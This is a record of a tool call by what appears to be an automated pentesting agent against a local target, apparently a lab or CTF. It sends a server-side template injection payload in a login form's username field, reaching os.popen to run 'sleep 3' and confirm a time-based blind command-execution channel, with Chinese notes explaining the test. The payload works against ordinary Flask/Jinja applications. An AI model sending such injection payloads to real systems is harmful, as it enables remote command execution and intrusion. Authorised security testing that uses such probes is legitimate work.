# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若响应时间\u003e3s则时间盲注通道有效","directly_call_identifier":"ssti_time_blind_sleep_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username={{config.__class__.__init__.__globals__['os'].popen('sleep 3').read()}}\u0026password=test","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32789/login"},"next_movements":[{"content":"验证时间盲注通道：发送sleep载荷观测响应延迟","id":"verify_blind_channel","op":"doing"}]}
```

